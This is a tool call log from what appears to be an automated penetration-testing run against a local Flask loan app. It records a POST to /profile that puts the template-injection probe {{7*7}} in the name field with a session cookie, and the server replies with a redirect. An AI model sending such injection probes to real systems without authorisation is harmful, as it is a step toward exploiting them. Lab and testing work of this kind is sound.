# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: update_profile_ssti_payload
- **Call ID**: 3If2WDCktCcvPWdePeQDJe0Tb1T

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content-type: application/x-www-form-urlencoded
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.apTdPQ.pcqXVadE7yNZnhKD_PemOcW-fEA'
https: auto
method: POST
post-params: name={{7*7}}&lastname=Doe&email=john@example.com&loan_amount=10000.0&loan_term_months=60&monthly_payment=212.47
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32793/profile
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32793/profile)
[info] request packet (442 bytes):
POST /profile HTTP/1.1
Host: 127.0.0.1:32793
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Cookie: session=eyJ1c2VyX2lkIjoxfQ.apTdPQ.pcqXVadE7yNZnhKD_PemOcW-fEA
Content-Length: 123

name=%7B%7B7%2A7%7D%7D&lastname=Doe&email=john%40example.com&loan_amount=10000.0&loan_term_months=60&monthly_payment=212.47
[info] remote 127.0.0.1:32793 is open
[info] dns: 238ns, connect: 501.187µs, server: 13.347889ms, total: 24.8286ms
[info] response: HTTP/1.1 302 FOUND (body size: 197)
[info] request packet [size:442] saved to /home/djx/yakit-projects/temp/http-request-1868339923.txt
[info] response packet [size:469] saved to /home/djx/yakit-projects/temp/http-response-3108941538.txt
[info] response packet (469 bytes):
HTTP/1.1 302 FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 03 Dec 2026 01:55:31 GMT
Content-Type: text/html; charset=utf-8
Location: /home
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Length: 197

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/home">/home</a>. If not, click the link.

``````````

## STDERR

(empty)
